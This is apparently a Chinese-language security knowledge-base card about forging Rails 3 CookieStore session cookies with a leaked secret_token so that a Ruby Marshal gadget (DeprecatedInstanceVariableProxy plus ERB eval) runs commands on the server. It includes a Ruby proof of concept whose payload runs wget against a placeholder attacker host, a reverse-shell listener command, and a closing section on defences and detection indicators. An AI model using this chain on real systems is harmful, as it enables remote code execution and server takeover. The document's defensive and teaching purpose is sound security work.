---
id: web-generic-ruby-rails-cookie-store-leaked-secret-token-marshal-rce
title: Rails 3 CookieStore 的 secret_token 从公开源码仓库泄露：用泄露密钥为含 Ruby Marshal gadget 的会话数据重算 HMAC 签名，伪造 _session cookie 触发反序列化 RCE
type: scenario
domain: web
path: web/generic
technique: rails-cookie-store-leaked-secret-token-marshal-gadget-rce
tags:
- web
- ruby
- rails
- cookie
- session
- hmac
- secret-leak
- deserialization
- marshal
- gadget
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1472
  verified_at: '2026-12-21T13:36:54+08:00'
  notes: 已对照原文与全部3图核对：Rails 3 CookieStore 的 Base64(Marshal.dump)--HMAC 结构、secret_token.rb 从公开仓库泄露、DeprecatedInstanceVariableProxy→ERB @src eval gadget、wget 回连、原文 cookie 为 40 位 hex 签名均与原文一致；平台名与署名已匿名化；dedup=new（top related 0.8927/0.8593/0.8994 均非同链，dedup_review 成立）；未实机复现。
url: /docs/web/generic/web-generic-ruby-rails-cookie-store-leaked-secret-token-marshal-rce/
draft: false
kb_aliases:
- Rails secret_token 泄露
- Rails CookieStore 反序列化
- secret_token.rb 源码泄露
- Rails 3.2 cookie 反序列化 RCE
- 伪造 Rails 签名会话 cookie
- Ruby Marshal session cookie 伪造
- Rails cookie 反序列化 RCE
---

## 一句话结论

Rails 3.x 应用用客户端 CookieStore 存 session（cookie 值形如 `Base64(Marshal.dump(session))--HMAC-SHA1(secret_token, data)`）。若其 `config/initializers/secret_token.rb` 里的 `secret_token` 因源码被推到公开仓库/备份泄露，攻击者可用泄露密钥为任意 Marshal 负载重算合法签名，伪造 `_<app>_session` cookie；服务端验签通过后 `Marshal.load` 载荷，其中的 Ruby Marshal gadget（`ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy` → `ERB` 的 `@src` eval）经 `method_missing` 触发，执行任意命令（原文以 `wget` 回连取得反弹 shell）。

## 原理

- **Rails 3 默认 CookieStore 格式**：会话保存在客户端 cookie（名字默认 `_<app>_session`，原文为 `_<app>-admin_session` 形式）；值由 `Base64(Marshal.dump(session))` 与 `--` 加签名组成。服务端用 `secret_token` 对 base64 数据做 HMAC（Rails 3 的 MessageVerifier 默认 SHA1，签名是 40 位十六进制），验签通过后 `Marshal.load(Base64.decode64(data))` 还原会话对象。原文 cookie 中 `--` 后正是 40 位 hex 签名。
- **签名密钥来源**：`secret_token` 写在 `config/initializers/secret_token.rb`（如 `Rails.application.config.secret_token = '...'`）。若该内部管理后台源码被放到公开代码托管仓库而线上未更换 secret，任何人都能拿到该密钥。
- **有了 secret 就能伪造**：签名只是 HMAC，不是加密；攻击者离线构造任意 `Marshal.dump` 数据、用泄露 secret 算出合法签名，填入 cookie 即可通过服务端验签，进入 `Marshal.load`——把“受签名保护的会话”变成任意 Ruby 对象的反序列化入口。
- **Marshal gadget 执行命令**：`ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy`（Rails 自带）在收到未定义方法时 `method_missing` 转发到 `@instance.__send__(@method)`；把 `@instance` 置为 `ERB.allocate`、`@src` 置为 `eval('system("wget http://<attacker>/x")')`（或 `%x(...)`/反引号）、`@method` 置 `:result`，则应用读取/访问该会话对象时调用 `ERB#result` → `eval(@src)` 执行命令。原文 cookie 解码后可见 `o:@ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy ... @instance o:ERB @src I"..."eval('system("wget http://<attacker>/...")') ... @method :result`。
- **触发点**：Rails 在处理带该 cookie 的请求时会还原/访问 session；对反序列化得到的 proxy 调用任意方法（如取 session 键值）即经 `method_missing` 走到 ERB 的 eval。

## 触发条件

- 目标为 Rails 3.x 且使用 CookieStore（会话在客户端 cookie，cookie 值带 `--` 签名、解码后为 Marshal 序列化数据；cookie 名 `_<app>_session` 或类似）。
- 应用的 `secret_token` 已泄露（公开 GitHub 仓库的 `secret_token.rb`、源码备份、目录遍历/文件读取等），且线上仍在用该 secret。
- 应用运行在会加载 ActiveSupport 的环境（Rails 应用默认满足），反序列化后对该对象有方法访问。
- 攻击者能向目标发送带自定义 cookie 的 HTTP 请求。

## 利用步骤

1. 从内部/管理后台域名与公开代码仓库枚举入手：原文在公开仓库中找到该监控管理后台的完整源码，读 `config/initializers/secret_token.rb` 拿到 `secret_token`（确认线上使用同一 secret）。
2. 用 Ruby 构造 Marshal gadget：`ERB.allocate` 设置 `@src`（`eval('system("wget http://<attacker>/x")')`），外包 `ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy`（`@instance`=ERB、`@method`=`:result`），`Marshal.dump` 后 Base64 编码。
3. 用泄露的 `secret_token` 对 base64 字符串计算 HMAC（Rails 3 默认 SHA1）得到签名，拼成 `<base64>--<sig>`，放入 `_<app>_session` cookie（原文 cookie 为 `_...-admin_session=BAhvOkBB...--92c6...e1f` 形态）。
4. 发送请求触发 `Marshal.load` 与 `method_missing` → `ERB#result` eval → `system("wget http://<attacker>/...")` 带外回连；攻击者事先在 VPS 监听并下发后续脚本，从而拿到 shell。
5. 原文成功后继续在主机上翻配置拿到云凭据（见关联卡）。

## PoC

```ruby
# 用泄露的 secret_token 伪造 Rails 3 CookieStore 会话（思路示意；需在加载 ActiveSupport 的 Ruby 环境）
require 'erb'
require 'base64'
require 'openssl'
require 'cgi'

secret = '<从 secret_token.rb 泄露的 secret_token>'

erb = ERB.allocate
erb.instance_variable_set :@src, "eval('system(\"wget http://<attacker>/x\")')"
erb.instance_variable_set :@lineno, 1
erb.instance_variable_set :@filename, '(erb)'

proxy = ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy.allocate
proxy.instance_variable_set :@instance, erb
proxy.instance_variable_set :@method, :result

data = Base64.strict_encode64(Marshal.dump(proxy))
sig  = OpenSSL::HMAC.hexdigest(OpenSSL::Digest::SHA1.new, secret, data)  # Rails 3 MessageVerifier 默认 HMAC-SHA1
cookie = "_<app>_session=#{CGI.escape("#{data}--#{sig}")}"
puts cookie
```

```text
# 原文 cookie（已去除平台名，结构相同）：
_<app>-admin_session=BAhvOkBBY3RpdmVTdXBwb3J0OjpEZXByZWNhdGlvbjo6RGVwcmVjYXRlZEluc3RhbmNlVmFyaWFibGVQcm94eQ...--<40 位十六进制 HMAC>
# 解码 base64 后的 Marshal 内容（节选）：
o:@ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy ... @instance o:ERB ... @src I"\"eval('system(\"wget http://<attacker>/<path>\")')\" ... @method :result
```

```bash
# 回连验证：攻击端监听，目标执行 wget 后拿到 shell
nc -lvnp 4444
```

## 变体与关联

- 通用 gadget 构造与 Erubis 变体：[[web-generic-ruby-marshal-deprecatedinstancevariableproxy-erb-erubis-eval-rce]]；本卡是其“Rails CookieStore + 泄露 secret_token 伪造签名 cookie”的完整入口场景。
- 同模式（签名密钥/默认 secret 泄露 + Marshal cookie 反序列化）：[[web-generic-rce-ghes-rack-session-cookie-default-secret-marshal-deserialization]]（Rack::Session::Cookie 默认 secret）、[[web-generic-rce-ghes-cve-2024-0200-unsafe-reflection-marshal-cookie-rce]]、[[web-generic-rce-rails-activestorage-cve-2019-5420-marshal-messageverifier-deserialization]]。
- 其他语言签名 cookie 伪造对照：[[web-generic-auth-cookie-php-serialized-signature-forge]]、[[web-python-deserialization-bottle-signed-cookie-pickle-rce]] 等。
- 密钥获取变体：secret_token 也可从源码备份文件、LFI 读 `config/initializers/secret_token.rb`、日志/错误页泄露等途径得到；拿到后同样可离线签任意 cookie。
- 边界：Rails 4+ 默认用加密 cookie（`secret_key_base`/encrypted cookies）或改用服务端 session store；Rails 3 若更换过 secret_token（旧 secret 失效）则无法伪造；只知道密钥但目标不反序列化 cookie（如 session store 在服务端）时该链不成立。

## 检测与防御

- **防御**：永远不要把 `secret_token`/`secret_key_base` 提交到公开仓库（用环境变量/密钥管理，仓库启用 secret scanning）；泄露过立即轮换 secret（使旧 cookie 全部失效）；改用服务端 session store 或加密 cookie；升级到受支持的 Rails。
- **检测**：请求 cookie `_*_session` 的 base64 解码后出现 `ActiveSupport::Deprecation`、`ERB`、`@src`、`eval(` 等对象/字符串；签名合法但内容异常；Web 进程派生 `wget`/`curl`/`bash` 等子进程；源码平台扫描到 `secret_token.rb` 类密钥泄露告警。
